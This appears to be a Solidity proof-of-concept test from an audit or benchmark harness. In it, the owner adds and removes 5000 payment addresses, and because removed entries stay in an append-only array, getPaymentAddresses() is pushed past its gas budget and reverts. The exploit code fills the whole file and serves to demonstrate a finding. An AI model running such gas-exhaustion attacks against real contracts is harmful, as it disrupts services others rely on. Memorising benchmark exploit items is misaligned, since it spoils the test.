// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        // Before churn: empty array, enumeration succeeds with a 10M gas budget.
        (bool okBefore, ) = address(blueprint).staticcall{gas: 10_000_000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertTrue(okBefore, "getPaymentAddresses should succeed before churn");

        // Owner churn: add then remove distinct addresses. removePaymentAddress
        // only flips paymentAddressEnableMp and never shrinks the append-only array.
        for (uint256 i = 0; i < 5000; i++) {
            address p = address(uint160(0x10000 + i));
            blueprint.addPaymentAddress(p);
            blueprint.removePaymentAddress(p);
        }

        // After churn: 5000 retained (disabled) entries make enumeration exceed
        // the same gas budget, so the view call reverts.
        (bool okAfter, ) = address(blueprint).staticcall{gas: 10_000_000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertFalse(okAfter, "getPaymentAddresses should fail after churn");

        // Array grew monotonically; removed entries are retained but disabled.
        address[] memory list = blueprint.getPaymentAddresses();
        assertEq(list.length, 5000, "array should retain all 5000 entries");
        assertEq(list[0], address(uint160(0x10000)), "first entry retained");
        assertFalse(
            blueprint.paymentAddressEnableMp(address(uint160(0x10000))),
            "removed entry should be disabled"
        );
    }
}
